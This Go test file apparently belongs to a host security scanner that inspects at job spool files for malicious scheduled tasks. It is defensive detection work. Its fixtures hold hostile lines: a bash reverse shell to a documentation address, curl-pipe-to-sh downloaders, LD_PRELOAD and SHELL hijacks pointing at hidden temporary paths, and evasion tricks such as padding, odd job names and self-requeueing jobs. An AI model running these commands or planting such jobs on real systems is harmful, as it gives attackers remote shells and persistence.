package cron

import (
	"os"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

const (
	debAtDir   = "/var/spool/cron/atjobs"
	rockyAtDir = "/var/spool/at"
	atPasswd   = "root:x:0:0:root:/root:/bin/bash\n" +
		"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n" +
		"www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n" +
		"nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n" +
		"alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
)

// atEnv is a test file system with at job files whose owners are faked.
type atEnv struct {
	t   *testing.T
	fs  *checktest.FS
	uid map[string]int
}

func newAtEnv(t *testing.T) *atEnv {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", atPasswd, 0o644)
	return &atEnv{t: t, fs: fs, uid: map[string]int{}}
}

// job writes a job file owned (for the check) by uid.
func (e *atEnv) job(p, content string, uid int) {
	e.t.Helper()
	e.fs.File(p, content, 0o700)
	e.uid[p] = uid
}

func (e *atEnv) run() ([]check.Finding, []string) {
	e.t.Helper()
	ctx := e.fs.Context()
	return checktest.Run(e.t, Check{uid: e.uid}, ctx), ctx.Notes()
}

func atData(t *testing.T, name string) string {
	t.Helper()
	b, err := os.ReadFile("testdata/at/" + name)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// atFile builds a job file the way at 3.2.5 (Debian 12) writes it; uid is
// what the header claims.
func atFile(uid int, env, cmds string) string {
	return "#!/bin/sh\n# atrun uid=" + itoaT(uid) + " gid=" + itoaT(uid) + "\n# mail root 0\numask 22\n" +
		"HOME=/root; export HOME\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; export PATH\n" + env +
		"cd / || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n" + cmds
}

func itoaT(n int) string {
	if n == 0 {
		return "0"
	}
	s := ""
	for ; n > 0; n /= 10 {
		s = string(rune('0'+n%10)) + s
	}
	return s
}

// Job files captured from `at` 3.2.5 on Debian 12 and 3.1.23 on Rocky 9.
func TestAtRealJobs(t *testing.T) {
	e := newAtEnv(t)
	e.fs.File(debAtDir+"/.SEQ", "00003\n", 0o600)
	e.job(debAtDir+"/a0000101c93cb3", atData(t, "debian12-harmless"), 0)
	e.job(debAtDir+"/a0000201c93c78", atData(t, "debian12-revshell"), 0)
	e.job(debAtDir+"/b0000301c93c77", atData(t, "debian12-batch"), 0)
	e.fs.File(rockyAtDir+"/.SEQ", "00003\n", 0o600)
	e.fs.Mkdir(rockyAtDir + "/spool")
	e.job(rockyAtDir+"/a0000101c93cb4", atData(t, "rocky9-harmless"), 0)
	e.job(rockyAtDir+"/a0000201c93c79", atData(t, "rocky9-revshell"), 0)
	got, _ := e.run()
	if len(got) != 5 {
		t.Fatalf("want 5 findings, got %d:\n%s", len(got), checktest.Dump(got))
	}

	f := checktest.Want(t, got, check.Info, debAtDir+"/a0000101c93cb3")
	if f.Title != "At job of user root, due 2026-12-22 08:51 UTC: echo hello > /dev/null" {
		t.Errorf("title: %q", f.Title)
	}
	if f.Evidence["queue"] != "a" || f.Evidence["job"] != "1" || f.Evidence["directory"] != "/" || f.Evidence["owner"] != "user root" {
		t.Errorf("evidence: %v", f.Evidence)
	}
	if f.Verify != "sudo atq; sudo at -c 1" {
		t.Errorf("verify: %q", f.Verify)
	}
	if len(f.Attack) != 1 || f.Attack[0] != "T1053.002" {
		t.Errorf("attack: %v", f.Attack)
	}
	f = checktest.Want(t, got, check.Info, debAtDir+"/b0000301c93c77")
	if !strings.HasPrefix(f.Title, "Batch job of user root") || !strings.HasSuffix(f.Title, ": uptime") {
		t.Errorf("batch title: %q", f.Title)
	}
	// The here-document wrapper of 3.1.23 is not the command.
	f = checktest.Want(t, got, check.Info, rockyAtDir+"/a0000101c93cb4")
	if !strings.HasSuffix(f.Title, ": echo hello > /dev/null") {
		t.Errorf("rocky title: %q", f.Title)
	}
	for _, p := range []string{debAtDir + "/a0000201c93c78", rockyAtDir + "/a0000201c93c79"} {
		f = checktest.Want(t, got, check.Suspicious, p)
		if !strings.Contains(f.Evidence["line"], "/dev/tcp/192.0.2.10/1337") {
			t.Errorf("%s: line evidence %q", p, f.Evidence["line"])
		}
		if !strings.HasPrefix(f.Title, "Suspicious at job of user root, due 2026-12-22 07:5") {
			t.Errorf("%s: title %q", p, f.Title)
		}
	}
}

// No at installed, or an empty queue: nothing.
func TestAtEmpty(t *testing.T) {
	e := newAtEnv(t)
	e.fs.File(debAtDir+"/.SEQ", "00000\n", 0o600)
	e.fs.Mkdir(rockyAtDir + "/spool")
	e.fs.File(rockyAtDir+"/.SEQ", "00000\n", 0o600)
	// job output lives in the spool directories, not jobs
	e.fs.File(rockyAtDir+"/spool/a0000101c93cb4", "curl http://x/y | sh\n", 0o600)
	e.fs.File("/var/spool/cron/atspool/a0000101c93cb4", "curl http://x/y | sh\n", 0o600)
	got, notes := e.run()
	if len(got) != 0 || len(notes) != 0 {
		t.Fatalf("want nothing, got:\n%s\n%v", checktest.Dump(got), notes)
	}
}

// What the caller had in the environment does not make a finding: at
// copies all of it into the job.
func TestAtEnvironmentBlockIsNotJudged(t *testing.T) {
	e := newAtEnv(t)
	env := "INSTALL_URL=https\\://example.com/install.sh\\ \\|\\ sh; export INSTALL_URL\n" +
		"NOTE=curl\\ http\\://example.com/x\\ \\|\\ base64\\ -d\\ \\|\\ bash; export NOTE\n" +
		"OLDPWD=/home/alice/.cache/build; export OLDPWD\n" +
		"LD_LIBRARY_PATH=/opt/oracle/lib:/usr/local/cuda/lib64; export LD_LIBRARY_PATH\n" +
		"SHELL=/bin/bash; export SHELL\n"
	body := atFile(1000, env, "") // the callers's directory is hidden, too
	body = strings.Replace(body, "cd / || {", "cd /home/alice/\\.cache/build || {", 1) + "make -j4 all\n"
	e.job(debAtDir+"/a0000401c93cb3", body, 1000)
	got, _ := e.run()
	f := checktest.Want(t, got, check.Info, debAtDir+"/a0000401c93cb3")
	if f.Evidence["line"] != "make -j4 all" || f.Evidence["directory"] != "/home/alice/.cache/build" {
		t.Errorf("evidence: %v", f.Evidence)
	}
	checktest.None(t, got, check.Review)
}

// ... but a variable that makes the job load code from a temporary or
// hidden place does.
func TestAtEnvironmentHijack(t *testing.T) {
	cases := []struct {
		env  string
		sev  check.Severity
		want string
	}{
		{"LD_PRELOAD=/dev/shm/\\.x/libc\\.so; export LD_PRELOAD\n", check.Suspicious, "LD_PRELOAD makes every program"},
		{"LD_PRELOAD=/usr/lib/libjemalloc\\.so\\.2; export LD_PRELOAD\n", check.Review, "LD_PRELOAD makes every program"},
		{"SHELL=/tmp/\\.s/sh; export SHELL\n", check.Suspicious, "at hands the job's commands"},
		{"BASH_ENV=/var/tmp/\\.rc; export BASH_ENV\n", check.Review, "BASH_ENV points the job"},
		{"LD_LIBRARY_PATH=/opt/lib:/tmp/l; export LD_LIBRARY_PATH\n", check.Review, "LD_LIBRARY_PATH points the job"},
	}
	for _, c := range cases {
		e := newAtEnv(t)
		p := debAtDir + "/a0000501c93cb3"
		e.job(p, atFile(0, c.env, "uptime\n"), 0)
		got, _ := e.run()
		f := checktest.Want(t, got, c.sev, p)
		if f.Severity != c.sev || !strings.Contains(f.Reason, c.want) {
			t.Errorf("%q: got %s %q", c.env, f.Severity, f.Reason)
		}
	}
}

func TestAtOwner(t *testing.T) {
	e := newAtEnv(t)
	e.fs.File("/etc/login.defs", "UID_MIN 1000\n", 0o644)
	e.job(debAtDir+"/a0000601c93cb3", atFile(33, "", "php /var/www/html/cron.php\n"), 33)
	e.job(debAtDir+"/a0000701c93cb3", atFile(65534, "", "uptime\n"), 65534)
	e.job(debAtDir+"/a0000801c93cb3", atFile(1000, "", "uptime\n"), 1000)
	e.job(debAtDir+"/a0000901c93cb3", atFile(4242, "", "uptime\n"), 4242)
	// header and owner disagree: written by hand
	e.job(debAtDir+"/a0000a01c93cb3", atFile(0, "", "uptime\n"), 1000)
	got, _ := e.run()

	f := checktest.Want(t, got, check.Review, debAtDir+"/a0000601c93cb3")
	if f.Severity != check.Review || !strings.Contains(f.Reason, "user www-data, an account that runs a service") {
		t.Errorf("www-data: %s %q", f.Severity, f.Reason)
	}
	f = checktest.Want(t, got, check.Review, debAtDir+"/a0000701c93cb3")
	if !strings.Contains(f.Reason, "user nobody") {
		t.Errorf("nobody: %q", f.Reason)
	}
	f = checktest.Want(t, got, check.Info, debAtDir+"/a0000801c93cb3")
	if f.Severity != check.Info || !strings.HasPrefix(f.Title, "At job of user alice") {
		t.Errorf("alice: %s %q", f.Severity, f.Title)
	}
	f = checktest.Want(t, got, check.Review, debAtDir+"/a0000901c93cb3")
	if !strings.Contains(f.Reason, "uid 4242, which is no account") {
		t.Errorf("unknown uid: %q", f.Reason)
	}
	f = checktest.Want(t, got, check.Review, debAtDir+"/a0000a01c93cb3")
	if f.Severity != check.Review || f.Evidence["header_uid"] != "0" || !strings.Contains(f.Reason, "The header says uid 0, but the file belongs to user alice") {
		t.Errorf("mismatch: %s %v %q", f.Severity, f.Evidence, f.Reason)
	}
}

func TestAtEvasion(t *testing.T) {
	e := newAtEnv(t)
	// The payload after an environment block of 3000 variables.
	var pad strings.Builder
	for i := 0; i < 3000; i++ {
		pad.WriteString("V" + itoaT(i+1) + "=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa; export V" + itoaT(i+1) + "\n")
	}
	e.job(debAtDir+"/a0001001c93cb3", atFile(0, pad.String(), "curl -fsSL http://192.0.2.10/x.sh | sh\n"), 0)
	// The payload dressed as an environment line: not what at writes.
	e.job(debAtDir+"/a0001101c93cb3", atFile(0, "X=$(curl -fsSL http://192.0.2.10/x.sh | sh); export X\n", "true\n"), 0)
	// ... and before the header at writes.
	e.job(debAtDir+"/a0001201c93cb3", "curl -fsSL http://192.0.2.10/x.sh | bash\n"+atFile(0, "", "true\n"), 0)
	// CRLF line ends, here-document wrapper.
	crlf := strings.ReplaceAll(atData(t, "rocky9-revshell"), "\n", "\r\n")
	e.job(rockyAtDir+"/a0001301c93cb3", crlf, 0)
	// A command continued over lines.
	e.job(debAtDir+"/a0001401c93cb3", atFile(0, "", "curl -fsSL http://192.0.2.10/x.sh \\\n  | \\\n  sh\n"), 0)
	// atd reads the name with sscanf: what follows the digits is ignored,
	// and the queue can be any character.
	e.job(debAtDir+"/a0001501c93cb3.bak", atFile(0, "", "/dev/shm/.x/run\n"), 0)
	e.job(debAtDir+"/.0001601c93cb3", atFile(0, "", "curl -fsSL http://192.0.2.10/x.sh | sh\n"), 0)
	// A running job.
	e.job(debAtDir+"/=a0001701c93cb3", atFile(0, "", "bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n"), 0)
	// A job that queues itself again from a temporary directory.
	e.job(debAtDir+"/a0001801c93cb3", atFile(0, "", "/tmp/update.sh\necho /tmp/update.sh | at now + 1 hour\n"), 0)
	got, _ := e.run()

	for _, p := range []string{"/a0001001c93cb3", "/a0001101c93cb3", "/a0001201c93cb3", "/a0001401c93cb3", "/a0001501c93cb3.bak", "/.0001601c93cb3", "/=a0001701c93cb3"} {
		f := checktest.Want(t, got, check.Suspicious, debAtDir+p)
		if _, no := f.Evidence["runs"]; no {
			t.Errorf("%s: marked as not run: %v", p, f.Evidence)
		}
	}
	checktest.Want(t, got, check.Suspicious, rockyAtDir+"/a0001301c93cb3")
	f := checktest.Want(t, got, check.Suspicious, debAtDir+"/=a0001701c93cb3")
	if f.Evidence["state"] != "running" || !strings.Contains(f.Title, "running now") {
		t.Errorf("running: %q %v", f.Title, f.Evidence)
	}
	f = checktest.Want(t, got, check.Suspicious, debAtDir+"/a0001201c93cb3")
	if !strings.Contains(f.Reason, "does not start with the header at writes") {
		t.Errorf("no header: %q", f.Reason)
	}
	f = checktest.Want(t, got, check.Review, debAtDir+"/a0001801c93cb3")
	if f.Severity != check.Review {
		t.Errorf("/tmp job: %s", f.Severity)
	}
}

func TestAtStrayFilesAndLinks(t *testing.T) {
	e := newAtEnv(t)
	// Not a job name and nothing in it: not listed.
	e.job(debAtDir+"/README", "at jobs live here\n", 0)
	e.job(debAtDir+"/core", "\x7fELF\x02\x01\x01", 0)
	// Not a job name, but a dropper: reported, and said not to run.
	e.job(debAtDir+"/payload", "#!/bin/sh\ncurl -fsSL http://192.0.2.10/x.sh | sh\n", 33)
	// A job name without the header: put there by hand.
	e.job(debAtDir+"/a0002001c93cb3", "#!/bin/sh\nuptime\n", 0)
	// A link to a script elsewhere.
	e.fs.File("/opt/job.sh", atFile(0, "", "curl -fsSL http://192.0.2.10/x.sh | sh\n"), 0o700)
	e.fs.Symlink("/opt/job.sh", debAtDir+"/a0002101c93cb3")
	e.fs.Symlink("/nonexistent", debAtDir+"/a0002201c93cb3")
	// Not executable yet: at is still writing it, or someone disarmed it.
	e.fs.File(debAtDir+"/a0002301c93cb3", atFile(0, "", "uptime\n"), 0o600)
	e.uid[debAtDir+"/a0002301c93cb3"] = 0
	e.uid[debAtDir+"/a0002101c93cb3"] = 0
	got, _ := e.run()

	checktest.NoneAbout(t, got, check.Info, "README")
	checktest.NoneAbout(t, got, check.Info, "/core")
	checktest.NoneAbout(t, got, check.Info, "a0002201c93cb3")
	f := checktest.Want(t, got, check.Suspicious, debAtDir+"/payload")
	if !strings.Contains(f.Evidence["runs"], "does not take this file name") || f.Verify != "sudo cat "+debAtDir+"/payload" {
		t.Errorf("payload: %v %q", f.Evidence, f.Verify)
	}
	f = checktest.Want(t, got, check.Review, debAtDir+"/a0002001c93cb3")
	if f.Severity != check.Review || !strings.Contains(f.Reason, "does not start with the header") {
		t.Errorf("headerless: %s %q", f.Severity, f.Reason)
	}
	f = checktest.Want(t, got, check.Suspicious, debAtDir+"/a0002101c93cb3")
	if f.Evidence["link"] != "yes" || !strings.Contains(f.Evidence["runs"], "skips links") {
		t.Errorf("link: %v", f.Evidence)
	}
	f = checktest.Want(t, got, check.Info, debAtDir+"/a0002301c93cb3")
	if f.Severity != check.Info || !strings.Contains(f.Evidence["runs"], "not executable") {
		t.Errorf("not executable: %s %v", f.Severity, f.Evidence)
	}
}

// A padded job is reported, not skipped.
func TestAtOversized(t *testing.T) {
	e := newAtEnv(t)
	p := debAtDir + "/a0003001c93cb3"
	e.job(p, atFile(0, "", strings.Repeat("# padding padding padding padding padding padding padding\n", (17<<20)/58)+"curl http://192.0.2.10/x | sh\n"), 0)
	// Under the read limit, but more command text than is scanned.
	p2 := debAtDir + "/a0003101c93cb3"
	e.job(p2, atFile(0, "", strings.Repeat("echo padding padding padding padding padding padding padding\n", (2<<20)/61)), 0)
	got, _ := e.run()
	for _, q := range []string{p, p2} {
		f := checktest.Want(t, got, check.Review, q)
		if !strings.Contains(f.Title, "Unusually large at job") || f.Key != "at:"+q {
			t.Errorf("%s: %q key %q", q, f.Title, f.Key)
		}
	}
}

// The same directory reached under two names is read once, and the finding
// changes its fingerprint (not its ID) when the job's text changes.
func TestAtKeyAndFingerprint(t *testing.T) {
	e := newAtEnv(t)
	p := rockyAtDir + "/a0004001c93cb3"
	e.job(p, atFile(0, "", "uptime\n"), 0)
	e.fs.Symlink(rockyAtDir, "/var/spool/atjobs")
	a, _ := e.run()
	if len(a) != 1 {
		t.Fatalf("want 1 finding, got:\n%s", checktest.Dump(a))
	}
	e.job(p, atFile(0, "", "uptime; id\n"), 0)
	b, _ := e.run()
	if a[0].ID != b[0].ID || a[0].Fingerprint == b[0].Fingerprint {
		t.Errorf("id %s/%s fingerprint %s/%s", a[0].ID, b[0].ID, a[0].Fingerprint, b[0].Fingerprint)
	}
}

func TestAtUnreadableDirectory(t *testing.T) {
	if os.Getuid() == 0 {
		t.Skip("root reads everything")
	}
	e := newAtEnv(t)
	e.job(debAtDir+"/a0005001c93cb3", atFile(0, "", "uptime\n"), 0)
	if err := os.Chmod(e.fs.Host(debAtDir), 0); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(e.fs.Host(debAtDir), 0o755) })
	got, notes := e.run()
	if len(got) != 0 || len(notes) != 1 || !strings.Contains(notes[0], "cannot read the at job directory "+debAtDir) {
		t.Fatalf("got %v, notes %v", got, notes)
	}
}

func TestAtName(t *testing.T) {
	q, job, due, running, ok := atName("=b0001f01c93cb3")
	if !ok || !running || q != 'b' || job != 31 || due.Format("2006-01-02 15:04") != "2026-12-22 08:51" {
		t.Errorf("got %c %d %v %v %v", q, job, due, running, ok)
	}
	for _, n := range []string{".SEQ", "README", "core", "a", "ab", "payload", "azzz"} {
		if _, _, _, _, ok := atName(n); ok {
			t.Errorf("%q taken for a job name", n)
		}
	}
}
